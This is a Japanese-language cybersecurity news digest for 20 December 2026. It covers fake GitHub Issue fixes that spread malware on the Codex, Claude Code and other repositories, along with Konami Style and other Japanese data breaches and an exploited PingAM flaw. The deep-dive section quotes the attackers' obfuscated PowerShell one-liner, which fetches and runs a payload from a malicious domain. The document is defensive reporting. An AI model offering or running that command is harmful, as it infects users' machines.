# 2026-12-20 サイバーセキュリティニュースまとめ

## 主要ポイント

* OpenAI CodexやClaude CodeなどのGitHub Issueに対し、個別のエラー内容に合わせた偽の修正方法（PowerShellコマンド）を返信してマルウェアを拡散する攻撃が確認された。
* コナミスタイル（Konami Style）で2003年まで遡る最大224万件の顧客登録情報などが流出したほか、国内の「Ci-en」や「東カレデート」でも大規模な個人情報漏洩の恐れが公表された。
* CISAは、Ping Identityのアクセス管理サーバー「PingAM」における緊急の脆弱性（CVE-2026-133146、CVSS 9.5）が悪用されているとしてKEVカタログに追加した。

## 開発者向け・マルウェア攻撃

OpenAIのCodexやAnthropicのClaude Code、v2rayN、Bambu StudioなどのGitHubリポジトリにおけるバグ報告（Issue）に対し、攻撃者が正規の解決策を装って悪意のあるPowerShellコマンドを実行させる手口が確認された。36のアカウントから45のリポジトリにわたり50件の悪意あるコメントが特定されており、元のバグ報告のエラー文字列やバージョン番号を引用するなど高度にパーソナライズされている点が特徴である。

## 個人情報漏洩・不正アクセス

国内外のオンラインサービスで大規模な情報漏洩事案が相次いで公表された。コナミの公式通販サイト「コナミスタイル」では2003年7月から2026年12月までの最大224万件の顧客登録情報と最大600万件の配送履歴が流出した可能性がある。また、株式会社エイシスの「Ci-en」では24,756名のクリエイター情報（うち16,938名の振込先口座情報を含む）、東京カレンダーの「東カレデート」では23,093名の会員プロフィールや生年月日などが漏洩した恐れがあることが明らかになった。

## 脆弱性・政府機関の警告

米国サイバーセキュリティ・インフラストラクチャセキュリティ庁（CISA）は、Ping Identity「PingAM」（旧ForgeRock Access Management）の深刻な脆弱性（CVE-2026-133146）を既知の悪用された脆弱性（KEV）カタログに追加した。デフォルト設定のセルフホスト環境でセルフサービス登録が公開されている場合、予約済みIDと一致するユーザー名を登録して一時的な特権アクセスを取得される恐れがある。

---

# 2026-12-20 サイバーセキュリティニュース詳細

## ニュース紹介

### 1. GitHub Issueの偽の修正提案によるマルウェア配布（OpenAI Codex、Claude Code等）

GitHub上のバグ報告に対し、攻撃者が同じバグに遭遇したと装い、偽の原因説明と「解決した」とするPowerShellのワンライナーコマンドを返信する攻撃が確認された。45のリポジトリで50件のコメントが見つかっており、OpenAI CodexやClaude Code、12万3,000以上のスターを持つv2rayN、Bambu Studioなどが標的となった。少なくとも1件では、バグを報告した開発者自身がコマンドを実行してしまったとみられている。

[出典: BleepingComputer - Fake fixes in OpenAI Codex, Claude Code GitHub Issues push malware](https://www.bleepingcomputer.com/news/security/fake-fixes-in-openai-codex-claude-code-github-issues-push-malware/)

### 2. コナミスタイルへの不正アクセスで最大224万件のアカウント情報流出の恐れ

コナミは、日本の公式オンラインストア「コナミスタイル（Konami Style）」のシステムが不正アクセスを受け、2003年7月24日から2026年12月16日までの最大224万件の顧客登録情報と最大600万件の配送取引記録が流出した可能性があると発表した。氏名、生年月日、電話番号、住所、メールアドレス、購入履歴、ログインIDなどが対象だが、パスワードやクレジットカード情報は含まれていない。また、すでに販売済みのデジタルゲームコードが取得された可能性もある。

[出典: BleepingComputer - Konami breach impacts up to 2.24 million accounts dating back to 2003](https://www.bleepingcomputer.com/news/security/konami-breach-impacts-up-to-224-million-accounts-dating-back-to-2003/)

### 3. CISA、Ping Identity「PingAM」の緊急脆弱性（CVE-2026-133146）をKEVに追加

CISAは、Ping Identityのアクセス管理サーバー「PingAM」における不適切な検証の脆弱性（CVE-2026-133146、CVSSスコア9.5）が実際に悪用されているとして、KEVカタログに追加し、連邦民間機関に対して2026年12月20日までの対応を求めた。対象はバージョン7.0.0〜8.1.1の一部であり、セルフホスト環境でトップレベルレルムのセルフサービス登録が有効になっている場合、攻撃者が権限昇格を行える可能性がある。

[出典: SecurityWeek - CISA Adds Critical Ping Identity PingAM Flaw to KEV Catalog](https://vertexaisearch.cloud.google.com/grounding-api-redirect/AUZIYQG7x5WxEfMxdhDeAuntaJ4jVfBIfrc6vdzI5j83BZsJOzS59Zkzw2OBEn2JdpY6ZM9qSDyyraGceZT4ofU4qyile7vYWOR93ieC-v3-MGMQVdqYWakN4kdSwM3DfVfKDKD8Ejipfse8gvAKT8nJccdREApOmZyWRkm8S1cUvqtiygt4LnmxRnZMFOfkUak=)

## 深掘り

### GitHub Issueを悪用したソーシャルエンジニアリング攻撃の手口

今回のGitHubにおける攻撃は、開発者がエラー解決を急いでいる心理を突いた巧妙なソーシャルエンジニアリングである。

#### パーソナライズされた偽の返信とAI活用の可能性

攻撃者のコメントは、元のIssueに記載されたエラー文字列やバージョン番号を再利用し、数分以内に投稿されるケースもあった。v2rayNの例では、中国語で書かれたバグ報告とログの内容を正確に参照した英語の偽修正案が投稿されていた。調査した研究者は、この高度なパーソナライズから、コメントがAIによって生成されている可能性を指摘している（未確認）。

#### 難読化されたPowerShellコマンドによる検知回避

提示されるPowerShellコマンドは `iex (irm ("s{0}slog.s{1}" -f "y","bs"))` のように書式演算子（`-f`）を用いてドメイン `syslog[.]sbs` を断片から組み立てており、平文でドメイン名が現れないように工夫されている。さらに、断片の分割方法はコメントごとに変えられており、フィルタリングやセキュリティ製品の検知を回避する狙いがあるとみられる。実行されるとメモリ上でペイロードが直接展開・実行される。

### 関連知識

#### 用語解説

* **KEV（Known Exploited Vulnerabilities）カタログ**: CISAが管理する、実際のサイバー攻撃で悪用が確認された脆弱性のリスト。連邦機関には期限内の修正が義務付けられている。
* **PingAM（旧ForgeRock Access Management）**: 認証、認可、シングルサインオン（SSO）、フェデレーション機能を提供する集中型アクセス管理サーバー。

#### 今後の展望

GitHubなどの開発者コミュニティでは、AIを悪用した迅速かつ文脈に沿ったフィッシングやマルウェア誘導が今後さらに増加する恐れがある。また、国内の「Ci-en」（約5年9か月間不備が存在）や「コナミスタイル」（2003年からのデータ）のように、長期間運用されているシステムの設定不備やレガシーデータの管理不備が突かれる事例が目立っており、定期的なアクセス制御の監査と不要データの削除が不可欠となる。

## 結論

2026年12月20日のセキュリティ動向からは、開発者を標的とした高度なソーシャルエンジニアリングと、長期間蓄積された顧客データの漏洩リスク、そして認証基盤の脆弱性悪用という3つの重大な脅威が浮き彫りとなった。組織および個人は、出所不明なコマンドの実行を避けるとともに、利用サービスの通知確認や多要素認証・パスワード管理の徹底、そして公開サーバーの脆弱性パッチ適用を迅速に行う必要がある。

## 主要引用

* BleepingComputer: "The command (shown below) assembles the domain syslog[.]sbs from fragments, so it never appears as plain text, then fetches and executes its contents in memory."
* BleepingComputer (Konami): "According to Konami's announcement, customer data between July 24, 2003 and December 16, 2026, may have been leaked"
* セキュリティ対策Lab (エイシス Ci-en): "不備は2021年2月から修正が行われた2026年11月24日まで存在していたことが判明しました。"
* セキュリティ対策Lab (東カレデート): "プロフィール、生年月日、内部管理用の会員IDが23,093名分、ビデオ通話関連情報が157名分対象となっています。"
* SecurityWeek (CISA/PingAM): "On Thursday, CISA added CVE-2026-133146 to its Known Exploited Vulnerabilities ( KEV ) catalog, urging federal civilian agencies to address it by December 20"
